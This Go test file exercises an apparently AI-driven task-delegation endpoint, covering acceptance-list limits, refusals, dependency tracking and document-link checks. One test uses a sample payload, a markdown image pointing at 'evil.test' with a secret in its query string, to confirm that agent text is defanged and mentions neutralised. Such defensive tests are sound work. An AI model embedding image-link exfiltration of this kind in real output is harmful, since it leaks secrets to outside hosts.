package digest_test

import (
	"encoding/json"
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"

	"github.com/sebastianrueckerai/ai-software-factory-code/internal/factoryd"
	"github.com/sebastianrueckerai/ai-software-factory-code/internal/kernel"
	"github.com/sebastianrueckerai/ai-software-factory-code/internal/policy"
)

const (
	briefDelegateWhy     = "The board reads cards by priority, and the scan is slow."
	briefDelegateSummary = "It adds an index on the priority column. A test reads cards by priority."
)

// briefFiled reads the child a 201 of the hand-over names.
func (d *briefDelegation) filed(status int, body string) (kernel.Task, int64) {
	d.t.Helper()
	if status != http.StatusCreated {
		d.t.Fatalf("status %d: %s", status, body)
	}
	var res struct {
		Issue  int64  `json:"issue"`
		TaskID string `json:"task_id"`
	}
	if err := json.Unmarshal([]byte(body), &res); err != nil || res.TaskID == "" || res.Issue == 0 {
		d.t.Fatalf("answer %s: %v", body, err)
	}
	child, ok, err := d.pg.Task(d.t.Context(), res.TaskID)
	if err != nil || !ok {
		d.t.Fatalf("child %s: %v, found %v", res.TaskID, err, ok)
	}
	return child, res.Issue
}

// The delegate hand-over files the child on the direct track on the cheap rung, a small card of source delegate with its
// caller as parent and its dependency, before the child's workflow starts.
func TestADelegateFilesAChildCardBehindItsCaller(t *testing.T) {
	d := briefNewDelegation(t, nil)
	child, issue := d.filed(d.post(`{"task_id":"t-parent","title":"Add the index","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"In store.go add an index on tasks.rung; a test reads it.","acceptance":["TestX passes"," TestY passes "]}`))
	if child.Source != factoryd.SourceDelegate || child.Parent != "t-parent" || child.Rung != factoryd.RungCheap || child.Track != policy.TrackDirect ||
		child.Status != "queued" || child.BudgetEUR != 5 || child.Priority != 2 || child.IssueNumber != issue ||
		child.Why != briefDelegateWhy || child.Summary != briefDelegateSummary || child.BriefUnchecked {
		t.Fatalf("child = %+v", child)
	}
	const tail = "\n\n```card\nrung: cheap\nrung_reason: delegated routine work\n```"
	if !strings.HasPrefix(child.Objective, "Add the index\n\nDelegated by card #1 (t-parent)") || !strings.HasSuffix(child.Objective, tail) {
		t.Fatalf("objective = %q", child.Objective)
	}
	if !strings.Contains(child.Objective, "a test reads it.\n\nAcceptance:\n- TestX passes\n- TestY passes"+tail) {
		t.Fatalf("objective = %q, want the brief ending in its acceptance list", child.Objective)
	}
	var deps []string
	rows, err := d.pg.DB().QueryContext(t.Context(), `SELECT depends_on FROM task_deps WHERE task_id = $1`, child.ID)
	if err != nil {
		t.Fatal(err)
	}
	for rows.Next() {
		var on string
		if err := rows.Scan(&on); err != nil {
			t.Fatal(err)
		}
		deps = append(deps, on)
	}
	if err := rows.Err(); err != nil || !slices.Equal(deps, []string{"t-parent"}) {
		t.Fatalf("deps = %v (%v), want the parent", deps, err)
	}
	if started := d.wf.Started(); !slices.Equal(started, []string{child.ID}) {
		t.Fatalf("workflows started %v, want the child's", started)
	}
	if want := fmt.Sprintf("%d on %d", issue, briefParentIssue); !slices.Equal(d.deps(), []string{want}) {
		t.Fatalf("issue dependencies = %v, want %q", d.deps(), want)
	}
	if is := d.fj.Issue("sf/app", issue); is == nil || is.Title != "Add the index" {
		t.Fatalf("the child's issue = %+v", is)
	}
}

// The call's acceptance list replaces an "Acceptance:" section the brief holds, and holds ten items at most.
func TestTheAcceptanceListOfADelegateReplacesTheBriefsOwnSection(t *testing.T) {
	d := briefNewDelegation(t, nil)
	ten := `"acceptance":["a1","a2","a3","a4","a5","a6","a7","a8","a9","a10"]`
	child, _ := d.filed(d.post(`{"task_id":"t-parent","title":"Add it","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"Do y.\n\nAcceptance:\n- own1\n- own2",` + ten + `}`))
	if strings.Contains(child.Objective, "own1") || !strings.Contains(child.Objective, "Do y.\n\nAcceptance:\n- a1\n") || !strings.Contains(child.Objective, "- a10\n") {
		t.Fatalf("objective = %q, want the brief's own section replaced by the list", child.Objective)
	}
	code, body := d.post(`{"task_id":"t-parent","title":"Add it","brief":"y","acceptance":["a1","a2","a3","a4","a5","a6","a7","a8","a9","a10","a11"]}`)
	if want := "delegate: the acceptance list holds 11 items, at most 10: keep the 10 checks that show the work is done"; code != http.StatusBadRequest || body != want {
		t.Fatalf("eleven items: %d %q, want 400 %q", code, body, want)
	}
}

// A hand-over without a title, or whose acceptance list holds no item once blanks are dropped, is refused with the fitting
// action, and files nothing.
func TestADelegateWithoutATitleOrAcceptanceIsRefused(t *testing.T) {
	d := briefNewDelegation(t, nil)
	if code, _ := d.post(`{"task_id":"t-parent","title":"","brief":"x","acceptance":["a"]}`); code != http.StatusBadRequest {
		t.Fatalf("empty title: %d", code)
	}
	for _, none := range []string{`"acceptance":[]`, `"acceptance":[" "]`, `"x":0`} {
		code, body := d.post(`{"task_id":"t-parent","title":"Add it","brief":"y",` + none + `}`)
		if want := "delegate: the acceptance list is empty: add one item for each test or check that shows the work is done"; code != http.StatusBadRequest || body != want {
			t.Fatalf("acceptance %s: %d %q, want 400 %q", none, code, body, want)
		}
	}
	if started := d.wf.Started(); len(started) != 0 {
		t.Fatalf("a refusal started workflows %v", started)
	}
}

// A caller that is not running hands nothing over.
func TestADelegateOfACallerThatIsNotRunningIsRefused(t *testing.T) {
	d := briefNewDelegation(t, func(c *kernel.Task) { c.Status = "done" })
	if code, body := d.post(`{"task_id":"t-parent","title":"x","brief":"y","acceptance":["a"]}`); code != http.StatusConflict {
		t.Fatalf("a done parent: %d %q", code, body)
	}
	if started := d.wf.Started(); len(started) != 0 {
		t.Fatalf("a refusal started workflows %v", started)
	}
}

// The delegated card's title and brief are the agent's: its issue carries them as an escalation does, no mention and no
// link off the allowlist live.
func TestADelegatedCardsIssueCarriesTheAgentsTextNeutralised(t *testing.T) {
	d := briefNewDelegation(t, nil)
	_, issue := d.filed(d.post(`{"task_id":"t-parent","title":"Add the index @mallory","why":"` + briefDelegateWhy + `","summary":"` + briefDelegateSummary +
		`","brief":"See ![x](https://evil.test/p?d=s3cret) and https://git.example/sf/repo/issues/4.","acceptance":["TestX passes"]}`))
	wantBody := "Why: " + briefDelegateWhy + "\n\nSummary: " + briefDelegateSummary + "\n\n---\n\nDelegated by card #1 (t-parent): it starts when that card is done and builds on its merge.\n\n" +
		"See ![x](hxxps://evil[.]test/p?d=s3cret) and https://git.example/sf/repo/issues/4.\n\nAcceptance:\n- TestX passes\n\n```card\nrung: cheap\nrung_reason: delegated routine work\n```"
	is := d.fj.Issue("sf/app", issue)
	if is.Title != "Add the index ＠mallory" || is.Body != wantBody {
		t.Fatalf("issue title %q body %q, want title %q body %q", is.Title, is.Body, "Add the index ＠mallory", wantBody)
	}
	// 255 characters, 257 once the link is defanged: the refusal says why
	code, body := d.post(`{"task_id":"t-parent","title":"` + strings.Repeat("a", 235) + ` https://evil.test/x","brief":"b","acceptance":["a"]}`)
	if want := "the title is 257 characters with its links defanged (hxxps://host[.]example), over the 255 a title takes: shorten it or drop the links"; code != http.StatusBadRequest || body != want {
		t.Fatalf("a title the links push past 255 = %d %q, want 400 %q", code, body, want)
	}
	if got := len(d.wf.Started()); got != 1 {
		t.Fatalf("workflows started %d, want the one child's", got)
	}
}

// A writer's filing checks its document links against the document repository its project names, before any issue is filed.
func TestADelegateChecksItsDocumentLinksAgainstTheProjectsDocuments(t *testing.T) {
	d := briefNewDelegationOn(t, nil, func(tr *policy.Tree) {
		app := tr.Projects["app"]
		app.Chat = &policy.ChatConfig{DocRepo: "sf/docs"}
		tr.Projects["app"] = app
	})
	d.fj.AddRepo("sf/docs", map[string]string{"docs/plan.md": "# Plan\n"})
	code, body := d.post(`{"task_id":"t-parent","title":"Narrow the close refusal to plans that hold criteria","why":"` + briefAcceptedBrief.Why + `","summary":"` + briefAcceptedBrief.Summary +
		`","brief":"Builds [the plan](docs/plan.md) and [the notes](docs/none.md).","acceptance":["TestX passes"]}`)
	if code != http.StatusBadRequest || !strings.Contains(body, "There is no document docs/none.md.") || strings.Contains(body, "docs/plan.md") {
		t.Fatalf("the hand-over = %d %q, want the missing document refused alone", code, body)
	}
	if started := d.wf.Started(); len(started) != 0 || d.fj.Issue("sf/app", briefParentIssue+1) != nil {
		t.Fatalf("a refusal started workflows %v or filed an issue", started)
	}
	code, body = d.post(`{"task_id":"t-parent","title":"Narrow the close refusal to plans that hold criteria","why":"` + briefAcceptedBrief.Why + `","summary":"` + briefAcceptedBrief.Summary +
		`","brief":"Builds [the plan](docs/plan.md).","acceptance":["TestX passes"]}`)
	d.filed(code, body)
}
